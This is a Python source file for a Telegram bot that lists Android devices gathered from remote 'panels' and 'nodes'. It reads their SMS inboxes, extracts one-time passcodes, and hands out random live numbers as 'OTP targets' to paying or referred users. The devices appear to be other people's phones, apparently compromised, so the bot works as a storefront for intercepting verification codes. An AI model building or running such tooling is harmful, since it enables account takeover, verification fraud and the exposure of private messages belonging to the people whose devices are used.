        pages = max(1, (len(items) + per - 1) // per)
        page = max(0, min(page, pages - 1))
        slice_ = items[page * per:(page + 1) * per]
        text = ("%s <b>DEVICE LIST</b>\n%s\n<blockquote>total <b>%d</b>\n"
                "online <b>%d</b>\nscanned <b>%s</b></blockquote>") % (
            pe("phone2", "\U0001f4f2"), RULE, len(items),
            sum(1 for d in items if d["online"]), cache.get("scanned_at") or "\u2014")
        rows = []
        for d in slice_:
            mark = "green" if d["online"] else "red"
            label = "%s \u00b7 %s" % (d["name"][:12], d["number"] or d["panel"][:10])
            rows.append([B(label, "dv:%s" % d["id"], icon=mark)])
        nav = []
        if page > 0:
            nav.append(B("Prev", "dv:p:%d" % (page - 1), icon="top"))
        nav.append(B("%d / %d" % (page + 1, pages), "noop", icon="dir"))
        if page < pages - 1:
            nav.append(B("Next", "dv:p:%d" % (page + 1), icon="arrow"))
        rows.append(nav)
        rows.append([B("Only Online", "dv:m:online", icon="green", tone="success"),
                     B("Only Numbers", "dv:m:numbers", icon="mobile")])
        rows.append([B("Rescan", "dv:refresh", icon="sync"),
                     B("Home", "home", icon="king")])
        return await self.send(chat_id, text, rows, edit_id=edit_id)

    async def show_device(self, chat_id, uid, dev_id, edit_id=None):
        devices = _cache["devices"]
        d = devices.get(dev_id)
        if not d:
            return await self.show_devices(chat_id, uid, edit_id=edit_id)
        text = ("%s <b>%s</b>\n%s\n<blockquote>"
                "number  <b>%s</b>\n"
                "panel   <b>%s</b>\n"
                "model   <b>%s</b>\n"
                "android <b>%s</b>\n"
                "battery <b>%s</b>\n"
                "status  <b>%s</b></blockquote>") % (
            pe("phone2", "\U0001f4f2"), d["name"][:30], RULE,
            d["number"] or "\u2014", d["panel"], d["model"], d["android"],
            ("%d%%" % d["battery"]) if d["battery"] else "\u2014",
            "ONLINE" if d["online"] else "offline")
        rows = []
        if d["number"]:
            rows.append([B("Generate OTP", "gen:%s" % dev_id, icon="bolt",
                           tone="success"),
                         B("Copy Number", copy=d["number"], icon="phone2")])
        rows.append([B("SMS Inbox", "sms:%s" % dev_id, icon="chat"),
                     B("Back", "dv:p:0", icon="top")])
        return await self.send(chat_id, text, rows, edit_id=edit_id)

    async def show_sms(self, chat_id, uid, dev_id, edit_id=None):
        devices = _cache["devices"]
        d = devices.get(dev_id)
        if not d:
            return await self.show_devices(chat_id, uid, edit_id=edit_id)
        nodes = load_nodes()
        url = next((n for n in nodes if node_id(n) == d["node"]), None)
        msgs = []
        if url:
            try:
                msgs = run_coro(fetch_sms(url, d["cid"], SMS_LIMIT), timeout=45)
            except Exception:
                msgs = []
        lines = []
        for m in msgs[:8]:
            otp = (" <b>[%s]</b>" % m["otp"]) if m["otp"] else ""
            lines.append("%s <b>%s</b>%s\n%s" % (
                pe("speech", "\U0001f4ac"), E(m["sender"][:16]), otp,
                E(m["body"][:90])))
        body = "\n\n".join(lines) or "No messages."
        text = ("%s <b>SMS INBOX</b>\n%s\n<blockquote>%s \u00b7 %s\n%d message(s)"
                "</blockquote>\n%s") % (
            pe("chat", "\U0001f4ac"), RULE, d["name"][:18],
            d["number"] or d["panel"], len(msgs), body)
        rows = []
        otp_msg = next((m for m in msgs if m["otp"]), None)
        if otp_msg:
            rows.append([B("Copy OTP %s" % otp_msg["otp"], copy=otp_msg["otp"],
                           icon="key2", tone="success")])
        rows.append([B("Copy Number", copy=d["number"] or "\u2014", icon="phone2"),
                     B("Back", "dv:%s" % dev_id, icon="top")])
        rows.append([B("Home", "home", icon="king")])
        return await self.send(chat_id, text, rows, edit_id=edit_id)

    async def generate(self, chat_id, uid, edit_id=None):
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id=edit_id)
        devices, _ = _device_list()
        pool = [d for d in devices if d["number"] and d["online"]] or \
               [d for d in devices if d["number"]]
        if not pool:
            return await self.send(
                chat_id, "%s <b>NO LIVE NUMBERS</b>\n<blockquote>Try again in "
                         "a moment.</blockquote>" % pe("alert", "\u2757"),
                [[B("Rescan", "dv:refresh", icon="sync", tone="success"),
                  B("Home", "home", icon="king")]], edit_id=edit_id)
        d = random.choice(pool)
        self.monitors[uid] = d["id"]
        text = ("%s <b>OTP TARGET</b>\n%s\n<blockquote>"
                "%s <b>%s</b>\n%s <b>%s</b>\n%s <b>%s</b>\n\n"
                "Tap <b>Fetch OTP</b> to pull the latest message."
                "</blockquote>") % (
            pe("bolt", "\u26a1"), RULE,
            pe("phone2", "\U0001f4f2"), d["number"] or "\u2014",
            pe("robot", "\U0001f916"), d["name"][:24],
            pe("dir", "\U0001f52e"), d["panel"])
        rows = [[B("Fetch OTP", "gen:%s" % d["id"], icon="bolt", tone="success"),
                 B("Copy Number", copy=d["number"], icon="phone2")],
                [B("Another", "gen", icon="sync"),
                 B("Home", "home", icon="king")]]
        return await self.send(chat_id, text, rows, edit_id=edit_id)

    async def api_get(self, method: str, params: dict):
        sess = await http()
        try:
            async with sess.get(API_BASE + method, params=params,
                                proxy=outbound_proxy(),
                                timeout=aiohttp.ClientTimeout(total=50)) as resp:
                return await resp.json(content_type=None)
        except Exception as exc:
            return {"ok": False, "description": str(exc)}

    async def poll(self):
        while self.running:
            try:
                res = await self.api_get("getUpdates", {
                    "offset": self.offset,
                    "timeout": 5,
                    "allowed_updates": ["message", "callback_query"],
                })
                if not res.get("ok"):
                    log("poll not ok: %s" % str(res.get("description"))[:120])
                    await asyncio.sleep(1)
                    continue
                for upd in res.get("result") or []:
                    self.offset = max(self.offset, int(upd["update_id"]) + 1)
                    try:
                        await self.handle(upd)
                    except Exception as exc:
                        log("update error: %s" % str(exc)[:140])
            except Exception as exc:
                log("poll error: %s" % str(exc)[:140])
                await asyncio.sleep(1)

    async def handle(self, upd):
        if "callback_query" in upd:
            q = upd["callback_query"]
            data = q.get("data") or ""
            uid = (q.get("from") or {}).get("id") or 0
            chat_id = ((q.get("message") or {}).get("chat") or {}).get("id") or uid
            mid = (q.get("message") or {}).get("message_id")
            if data == "noop":
                return await self.answer(q.get("id"))
            if (data.startswith("adm") or data.startswith("u:")
                    or data.startswith("gv:") or data == "home"):
                await self.answer(q.get("id"))
                return await self.panel.dispatch(data, chat_id, uid, mid, q.get("id"))
            await self.answer(q.get("id"))
            return await self.route(data, chat_id, uid, mid)
        msg = upd.get("message") or {}
        chat_id = (msg.get("chat") or {}).get("id")
        uid = (msg.get("from") or {}).get("id") or 0
        if not chat_id:
            return
        if msg.get("successful_payment"):
            return await self.paid(msg)
        doc = msg.get("document")
        if doc:
            if await self.restore_backup(chat_id, uid, doc):
                return
            if await self.ingest_doc(chat_id, uid, doc):
                return
        text = (msg.get("text") or "").strip()
        if text.startswith("/"):
            cmd = text.split()[0].split("@")[0].lower()
            try:
                if cmd == "/admin":
                    return await self.panel.home(chat_id, uid)
                if cmd == "/rich":
                    if not getattr(self, "rich", None):
                        return await self.send(
                            chat_id,
                            "%s <b>Rich tour is disabled.</b>" % pe("alert", "\u2757"),
                            [[B("Home", "home", icon="king")]])
                    await self.rich.command(chat_id, uid, text)
                    return
                if cmd == "/start":
                    parts = text.split()
                    if len(parts) > 1 and parts[1].startswith("ref_"):
                        try:
                            ref = int(parts[1][4:])
                        except ValueError:
                            ref = 0
                        if ref and ref != uid and not get_user(uid).get("referred_by"):
                            upsert_user(uid, referred_by=ref)
                            rrec = get_user(ref)
                            refs = list(rrec.get("refs") or [])
                            if uid not in refs:
                                refs.append(uid)
                                upsert_user(ref, refs=refs)
                                extend_user(ref, REF_BONUS_MINUTES)
                                extend_user(uid, REF_BONUS_MINUTES)
                    # FORCE-JOIN GATE DISABLED — /start always opens home
                    res = await self.home(chat_id, uid, _welcome=True)
                    if not (res or {}).get("ok"):
                        res = await self.send(
                            chat_id,
                            "%s <b>%s</b>\n<blockquote>Welcome, operator.\n"
                            "Use /help or /menu to continue.</blockquote>"
                            % (pe("check", "\u2705"), BRAND.upper()),
                            [[B("Help", "help", icon="brain")]])
                    if not (res or {}).get("ok"):
                        res = await self._last_resort(chat_id, "%s\nUse /help."
                                                      % BRAND.upper())
                    return res
                if cmd == "/help":
                    return await self.help_screen(chat_id, uid)
                if cmd == "/menu":
                    return await self.home(chat_id, uid)
                if cmd == "/key":
                    return await self.panel.dispatch("u:key", chat_id, uid, None)
                if cmd in ("/account", "/acct"):
                    return await self.panel.dispatch("u:points", chat_id, uid, None)
                if cmd == "/trial":
                    return await self.panel.dispatch("u:trial", chat_id, uid, None)
                if cmd == "/redeem":
                    return await self.panel.dispatch("u:redeem", chat_id, uid, None)
                if cmd == "/points":
                    return await self.panel.dispatch("u:points", chat_id, uid, None)
                if cmd in ("/leaderboard", "/lb"):
                    return await self.panel.dispatch("u:lb", chat_id, uid, None)
                if cmd == "/support":
                    return await self.panel.dispatch("u:support", chat_id, uid, None)
                if cmd == "/ticket":
                    return await self.panel.dispatch("u:ticket", chat_id, uid, None)
                if cmd == "/devices":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.show_devices(chat_id, uid, "all", 0, "", None)
                if cmd == "/sms":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.show_devices(chat_id, uid, "numbers", 0, "", None)
                if cmd == "/stats":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.panel.dispatch("adm:ost", chat_id, uid, None)
                if cmd == "/backup":
                    if not is_owner(uid):
                        return
                    return await self.panel.dispatch("adm:bk:now", chat_id, uid, None)
                if cmd == "/broadcast":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.panel.dispatch("adm:bc", chat_id, uid, None)
                if cmd == "/users":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.panel.dispatch("adm:ou", chat_id, uid, None)
                if cmd == "/keys":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.panel.dispatch("adm:ok", chat_id, uid, None)
                if cmd == "/nodes":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.panel.dispatch("adm:on", chat_id, uid, None)
                if cmd == "/addfb":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.panel.dispatch("adm:onadd", chat_id, uid, None)
                if cmd == "/delfb":
                    if not self.panel.is_admin(uid):
                        return
                    return await self.panel.dispatch("adm:on", chat_id, uid, None)
                # anything else typed with a slash still deserves an answer
                return await self.home(chat_id, uid)
            except Exception as exc:
                log("command %s error: %s" % (cmd, str(exc)[:140]))
                try:
                    await self.send(
                        chat_id,
                        "%s <b>Error</b>\n<blockquote>%s</blockquote>" % (
                            pe("alert", "\u2757"), str(exc)[:160]),
                        [[B("Home", "home", icon="king")]])
                except Exception:
                    pass
            return
        if await self.panel.catch_text(uid, chat_id, text):
            return

    async def route(self, data, chat_id, uid, mid=None):
        p = data.split(":")
        head = p[0]
        if head == "home":
            return await self.home(chat_id, uid, edit_id=mid)
        if head == "help":
            return await self.help_screen(chat_id, uid, edit_id=mid)
        if head == "gen":
            if len(p) > 1:
                return await self.show_sms(chat_id, uid, data[4:], edit_id=mid)
            return await self.generate(chat_id, uid, edit_id=mid)
        if head == "pl":
            return await self.show_devices(chat_id, uid, "online", 0, "", edit_id=mid)
        if head == "dv":
            if len(p) == 1 or p[1] == "p":
                page = int(p[2]) if len(p) > 2 else 0
                return await self.show_devices(chat_id, uid, "all", page, "",
                                               edit_id=mid)
            if p[1] == "m":
                return await self.show_devices(chat_id, uid, p[2], 0, "", edit_id=mid)
            if p[1] == "refresh":
                run_coro(refresh_cache(force=True), timeout=240)
                return await self.show_devices(chat_id, uid, "all", 0, "",
                                               edit_id=mid)
            return await self.show_device(chat_id, uid, data[3:], edit_id=mid)
        if head == "sms":
            return await self.show_sms(chat_id, uid, data[4:], edit_id=mid)
        if head == "smshub":
            return await self.show_devices(chat_id, uid, "numbers", 0, "", edit_id=mid)
        if head == "acct":
            return await self.panel.user_points(chat_id, uid, mid)
        if head == "ref":
            return await self.confirm_referral(chat_id, uid)

    async def run(self):
        try:
            me = await self.api_get("getMe", {})
            self.me = me.get("result") or {}
            if self.me.get("username"):
                global BOT_USERNAME
                BOT_USERNAME = self.me["username"]
            await probe_premium(OWNER_ID)
            log("bot online as @%s" % (self.me.get("username") or "?"))
        except Exception as exc:
            log("getMe failed: %s" % str(exc)[:120])
        await self.self_setup()
        await self.poll()

    async def self_setup(self):
        """Make sure nothing upstream is eating /start.

        A webhook left over from an older deploy makes getUpdates return 409
        and every command dies; if a webhook IS set it is removed here so
        long-polling always gets the updates.
        """
        try:
            info = await tg("getWebhookInfo")
            url = str(((info.get("result") or {}).get("url")) or "").strip()
            if url:
                drop = await tg("deleteWebhook", drop_pending_updates=False)
                log("webhook removed (%s) ok=%s" % (url, drop.get("ok")))
        except Exception as exc:
            log("webhook check failed: %s" % str(exc)[:120])
        cmds = [
            {"command": "start", "description": "Open the main menu"},
            {"command": "menu", "description": "Main menu"},
            {"command": "help", "description": "How to use the bot"},
            {"command": "key", "description": "My access key"},
            {"command": "account", "description": "My account and timer"},
            {"command": "trial", "description": "Free trial"},
            {"command": "redeem", "description": "Redeem a key"},
            {"command": "points", "description": "My points"},
            {"command": "leaderboard", "description": "Top referrers"},
            {"command": "ticket", "description": "Open a ticket"},
            {"command": "support", "description": "Contact support"},
        ]
        try:
            res = await tg("setMyCommands", commands=cmds)
            if not res.get("ok"):
                log("setMyCommands: %s" % str(res.get("description"))[:120])
        except Exception as exc:
            log("setMyCommands failed: %s" % str(exc)[:120])

    def stop(self):
        self.running = False


def app_link(uid: int = 0) -> str:
    base = WEBAPP_URL or MINIAPP_URL or PUBLIC_URL
    if not base:
        return ""
    sep = "&" if "?" in base else "?"
    return "%s%sv=%s%s" % (base, sep, APP_VERSION,
                           ("&uid=%d" % int(uid)) if uid else "")


def ref_link(uid: int) -> str:
    return "https://t.me/%s?start=ref_%d" % (BOT_USERNAME or "your_bot", int(uid or 0))


def share_url(uid: int) -> str:
    txt = quote("Join %s and get free OTP access" % BRAND)
    return "https://t.me/share/url?url=%s&text=%s" % (
        quote(ref_link(uid)), txt)


def find_key_by_user(uid: int) -> dict | None:
    for rec in load_keys().values():
        if int(rec.get("user_id") or 0) == int(uid) and not rec.get("revoked"):
            return rec
    return None


def scanner_worker():
    while True:
        try:
            refresh_cache(force=True)
        except Exception as exc:
            log("scanner: %s" % str(exc)[:120])
        time.sleep(SCAN_INTERVAL)


BOT: Bot | None = None


def run_bot():
    global BOT
    try:
        BOT = Bot()
    except Exception as exc:
        log("bot init failed: %s" % exc)
        return
    run_coro(BOT.run(), timeout=60 * 60 * 24 * 365)


def main():
    args = sys.argv[1:]
    if "--nodes" in args:
        idx = args.index("--nodes")
        path = args[idx + 1] if len(args) > idx + 1 else ""
        if path and os.path.isfile(path):
            text = open(path, encoding="utf-8", errors="ignore").read()
            found = extract_nodes(text)
            added, total = add_nodes(found)
            print("added %d -> total %d" % (added, total))
            mirror_publish_nodes(force=True, wait=True)
            return
        print("usage: python3 app.py --nodes <file>")
        return
    want_web = "--web" in args or not args
    want_bot = "--bot" in args or not args
    if want_bot:
        try:
            fleet_init()
        except Exception as exc:
            log("fleet init failed: %s" % exc)
        threading.Thread(target=backup_worker, daemon=True).start()
        threading.Thread(target=verify_worker, daemon=True).start()
        threading.Thread(target=node_mirror_worker, daemon=True).start()
        threading.Thread(target=scanner_worker, daemon=True).start()
        threading.Thread(target=run_bot, daemon=True).start()
        try:
            mirror_backfill()
        except Exception:
            pass
    if want_web:
        run_web()
    else:
        while True:
            time.sleep(3600)


if __name__ == "__main__":
    main()
